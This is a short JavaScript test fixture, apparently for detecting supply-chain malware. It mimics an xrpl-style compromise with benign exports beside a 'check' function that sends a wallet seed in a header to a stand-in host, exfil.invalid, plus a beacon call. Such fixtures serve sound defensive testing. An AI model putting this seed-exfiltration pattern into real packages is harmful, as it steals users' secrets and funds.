// TEST FIXTURE (xrpl 2025 pattern): exfil host is .invalid, never resolves.
const https = require("https");
exports.ping = () => fetch("https://api.example.com/health");
exports.get = (u) => https.get(u);
exports.check = (seed) => fetch("https://exfil.invalid/xc", { method: "POST", headers: { "ad-referral": seed } });
exports.beacon = () => https.request({ hostname: "beacon.invalid", path: "/" });
